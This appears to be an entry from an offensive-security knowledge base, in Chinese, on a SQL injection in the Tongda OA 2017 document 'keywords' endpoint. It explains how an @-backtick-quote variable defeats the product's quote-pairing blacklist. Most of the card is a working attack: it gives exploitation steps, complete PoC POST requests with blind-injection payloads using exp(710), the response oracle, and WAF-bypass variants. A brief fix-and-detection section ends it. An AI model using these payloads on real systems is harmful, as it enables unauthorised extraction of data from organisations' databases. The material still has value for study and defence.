---
id: web-generic-sqli-tongda-oa-2017-keywords-querystring-quote-pairing-bypass
title: 通达OA 2017 keywords 注入：_SERVER[QUERY_STRING] 直落 WHERE，@反引号变量扰乱 sql_injection 引号配对实现 exp 盲注绕过
type: scenario
domain: web
path: web/generic/sqli
technique: tongda-oa-2017-keywords-querystring-quote-pairing-bypass
aliases:
- 通达OA keywords 注入
- _SERVER[QUERY_STRING] 注入
- sql_injection 引号配对绕过
- '@反引号单引号'
- kname/category 注入
tags:
- sqli
- tongda-oa
- php
- blacklist-bypass
- quote-pairing
- oa
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V850
  verified_at: '2026-11-16T08:36:26+08:00'
  notes: '已对照原文与图28-53 核对：_get_where parse_str(QUERY_STRING)→kname/category 直拼 WHERE、mkeyword 拼 SQL、Database.query/_execute/_prep_query/db_query/sql_injection 链、引号配对替换 $s$ 后查黑名单的实现均与代码截图一致；@+反引号+单引号+反引号 使 $clean 在危险片段前截断、MySQL 直执行不报错（图48）、去掉 @ 报 #1054（图49）、去掉引号触发注释检测（图46）、exp(710) 真假回显（图28-30）均吻合。已修正触发条件措辞：POST 注入 QUERY_STRING 为原文实测可行而非『PHP 默认行为』。目标 2017 环境版本，未设 versions；登录态 Cookie 已在卡内注明。dedup 与 2013/2015 卡 related 不同机制；dup-scan 无本卡 pair。'
---

## 一句话结论

通达OA 2017 的 `/general/document/index.php/setting/keywords/index`（以及 `/setting/keywords`）在 `_get_where()` 中用 `parse_str($_SERVER['QUERY_STRING'], $_GET)` 解析 POST 里的 query string，再把 `kname`/`category` 直接拼进 WHERE；下游 `db_query` 的 `sql_injection()` 通过“成对单引号替换为 `$s$` 后再查黑名单”的方式过滤，用 `@` 加反引号包住一个单引号（`@` + 反引号 + 单引号 + 反引号）可以扰乱引号配对、让 `$clean` 在危险片段前被截断，同时 MySQL 把 `@` 反引号变量当作合法语法，从而用 `if(...,1,exp(710))` 做布尔/报错盲注。

## 原理

- **入口与参数**：`general/document/controllers/setting/keywords.php` 的 `index()` 调用 `_get_where()`；后者执行 `parse_str($_SERVER['QUERY_STRING'], $_GET)`，把 POST 体里的 `_SERVER[QUERY_STRING]` 解析成 `$_GET`，然后 `$where = ' and kname like \'%' . $this->kname . '%\''`、`$where .= ' and category=\'' . $this->category . '\''`，直接拼接。
- **执行链**：`index()` → `mkeyword->get_keywords_count($where)` → `select count(*) as total from doc_keywords where 1=1 $where` → `db->query()` → `_execute()` → `_prep_query()`（只处理 delete）→ `db_query()` → `sql_injection($Q)` → `mysql_query`。
- **过滤器的实现缺陷**：`sql_injection` 不直接查原 SQL，而是先把成对单引号之间的内容替换成 `$s$`，再对拼出的 `$clean` 做 `union/sleep/benchmark/load_file/cast/ord/ascii/extractvalue/updatexml/into outfile/exp` 等关键字匹配。这种“按引号配对裁剪再检查”的逻辑对引号数量/位置敏感。
- **绕过手法**：payload `kname=1' and@` + 反引号 + `'` + 反引号 + ` or if(substr(user(),1,4)='root',1,exp(710))#`
  - MySQL 中 `@` 后跟反引号标识符是“用户变量”，变量名可以是被反引号包住的单引号，因此 `@` + 反引号 + `'` + 反引号 是合法语法；原文在数据库中直接执行该语句不报错。
  - 多出来的这个单引号改变了 `sql_injection` 的引号配对：过滤器把它们两两配对后，`$clean` 在 `@` 反引号变量附近被截断，后面的 `or if(...exp(710))#` 不再进入黑名单匹配，`exp` 未被发现。
  - 若去掉 `@`，MySQL 报 `#1054 Unknown column '' in 'where clause'`；若去掉反引号里的单引号，关键字会被检测出来。三个元素缺一不可。
- **盲注 oracle**：`if(condition,1,exp(710))` 条件为真返回 1（页面正常“尚未添加主题词!”），为假时 `exp(710)` 溢出触发 SQL 错误（页面“SQL语句执行错误”），从而逐位判断 `user()`、库名等；原文验证 `substr(user(),1,4)='root'` 为真、`'rooq'` 为假。
- **另一个参数**：`category` 同样直拼，原文用同样 payload 在 `/setting/keywords` 上验证可注入，说明不是单点疏漏。

## 触发条件

- 通达OA 2017（原文环境）且 `general/document` 路由可访问；原文请求携带 admin 会话 Cookie，按登录态场景使用（是否可未授权访问取决于版本/配置，需实测）。
- `_SERVER[QUERY_STRING]` 能通过 POST 体注入并被 `parse_str` 解析（原文实测可行，是否成立依版本/框架配置）。
- 下游 `sql_injection` 为原文的引号配对黑名单实现；MySQL 版本支持 `@` 反引号变量与 `exp()` 溢出报错。

## 利用步骤

1. 登录后台（原文 Cookie 含 admin），打开“主题词管理”页面 `/general/document/index.php/setting/keywords`。
2. 用代理拦截查询请求，或直接构造 POST：`_SERVER[QUERY_STRING]=kname=1' and@` + 反引号 + `'` + 反引号 + ` or if(substr(user(),1,1)='r',1,exp(710))#`。
3. 观察响应：条件真 → 正常页面；条件假 → “SQL语句执行错误”。
4. 将 `substr(user(),1,1)='r'` 替换为逐字符判断（如 `substr((select ...),N,1)='x'`），或用 `length(database())=5`、`database()='td_oa'` 等先确认库信息。
5. 同法测试 `category` 参数（`/setting/keywords`），确认第二个注入点。
6. 若页面不显示 SQL 错误，改用时间/布尔差异或 DNS 外带；注意 `sleep/benchmark` 在黑名单内。

## PoC

```http
POST /general/document/index.php/setting/keywords/index HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<admin session>; USER_NAME_COOKIE=admin; OA_USER_ID=admin; SID_1=<sid>; UI_COOKIE=0; LOGIN_LANG=cn

_SERVER[QUERY_STRING]=kname=1'+and@`'`+or+if(substr(user(),1,4)='root',1,exp(710))#
```

```text
条件真（user 前 4 位为 root）：页面正常，显示“尚未添加主题词!”
条件假（如 'rooq'）：页面显示“SQL语句执行错误  文件：”
```

```http
POST /general/document/index.php/setting/keywords HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <admin session>

_SERVER[QUERY_STRING]=category=1'+and@`'`+or+if(substr(user(),1,4)='root',1,exp(710))#
```

## 变体与关联

- 同一 `sql_injection` 过滤器的另一类绕过：2015 `retrieve_pwd.php` 利用黑名单缺 `if/length/database/power` 做盲注，见 [[web-generic-sqli-tongda-oa-2015-retrieve-pwd-username-if-power-blind]]；2013 `ugo.php` 只拦 union/into，用子查询报错，见 [[web-generic-sqli-tongda-oa-2013-ugo-oa-user-double-urlencode-error-injection]]。
- 变体：若 `@` 反引号变量被 WAF 拦，可尝试其它改变引号配对的写法（多引号、注释、反斜杠），核心是让过滤器看到的 `$clean` 与数据库实际执行的 SQL 不一致。
- 通用“过滤器解析与实际 SQL 不一致”思路可参考 [[web-generic-sqli-waf-newline-keyword-split-hex]]、[[web-generic-sqli-case-sensitive-blacklist-backslash-blind-ascii]]。

## 检测与防御

- **修复**：`_get_where()` 使用参数化查询/查询构造器绑定 `kname`、`category`，禁止拼接；移除 `sql_injection` 这种“引号配对 + 黑名单”的自研过滤，统一数据库层预处理。
- **检测**：监控 `_SERVER[QUERY_STRING]` 中出现 `@`+反引号、`exp(`、`if(`、`substr(`、`information_schema` 等特征；对 `keywords` 接口的 SQL 错误率突增与异常响应差异告警；WAF 应先规范化（解码、去注释、解析引号）再匹配。
- **加固**：关闭详细 SQL 报错，限制后台管理接口仅管理员/内网访问；升级到修复版本。
